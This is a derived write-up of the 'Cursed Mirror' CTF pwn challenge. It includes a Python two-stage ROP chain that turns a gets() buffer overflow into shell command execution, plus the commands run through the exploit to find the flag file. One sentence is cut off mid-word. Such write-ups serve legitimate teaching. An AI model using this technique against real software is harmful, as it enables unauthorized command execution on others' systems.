# Cursed Mirror

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C7AA75C7BC38F82B`
> Repository: Gems52/deadface-ctf-2026-writeups
> Original path: writeups/pwn/cursed-mirror.md
> Source: https://github.com/Gems52/deadface-ctf-2026-writeups/blob/ea9f891a7b86244656e60ddbad81cf3c8d8fe231/writeups/pwn/cursed-mirror.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

The third and final stage of this investigation: a small interactive "mirror" game with a text menu. Once again, no password; the vulnerability is reachable directly through normal gameplay.

## Concept

Reproduce the documented solution for Cursed Mirror and recover the flag.

## Objective

Reproduce the documented solution for Cursed Mirror and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Step 3: A two-stage ROP chain
- Step 4: Finding the real flag file name
- Flag

## Tools

python, file

## Phases

### analysis: Step 3: A two-stage ROP chain

This challenge is trickier because Enter_The_Mirror needs a pointer to an actual shell command string, something not directly controlled by address. The solution is to use the overflow twice: 1. Use the pop rdi; ret gadget to point rdi at a fixed, writable memory address (an existing global variable called string1, at 0x4060c0, safe to overwrite because there is no PIE, so this address never changes). 2. Call gets() again from inside the chain. This reads a whole new line of choice, the shell co

```python
pop_rdi = 0x401da5           # pop rdi ; ret
gets_plt = 0x4010e0          # gets@plt
string1_addr = 0x4060c0      # fixed, writable .data address
enter_the_mirror = 0x40180d  # Enter_The_Mirror(char *cmd) -> system(cmd)

offset = 0x40 + 8
rop = b"A" * offset
rop += p64(pop_rdi) + p64(string1_addr)
rop += p64(gets_plt)
rop += p64(pop_rdi) + p64(string1_addr)
rop += p64(enter_the_mirror)

r.sendlineafter(b">", b"2")                     # choose menu option 2
r.sendline(rop)                                 # trigger the overflow
r.send(b"x")                                    # satisfy one last getchar(), NO newline
r.sendline(b"cat /app/secretflag.txt")          # injected shell command
```

### flag_recovery: Step 4: Finding the real flag file name

The first attempt, cat flag.txt, returned "No such file or directory", proving code execution worked, just with the wrong filename. Running ls -la /app through the same exploit revealed the real file: secretflag.txt.

```bash
ls -la /app
-rwxrwxr-x 1 nobody nogroup 25896 Aug 27 16:24 run
-rw-r--r-- 1 nobody nogroup 21    Aug 27 16:58 secretflag.txt
```

**Expected:** returned "No such file or directory", proving code execution worked, just with the wrong filename.

### flag_recovery: Flag

Lesson: a buffer overflow does not have to pivot to a pre-built "win" function; it can be used to write arbitrary data into the process's own memory first, turning any available call to system() into full command execution. ← Back to index

Documented artifact:

## Source

- Repository: `Gems52/deadface-ctf-2026-writeups`
- Path: `writeups/pwn/cursed-mirror.md`
- Commit: `ea9f891a7b86244656e60ddbad81cf3c8d8fe231`
- URL: https://github.com/Gems52/deadface-ctf-2026-writeups/blob/ea9f891a7b86244656e60ddbad81cf3c8d8fe231/writeups/pwn/cursed-mirror.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
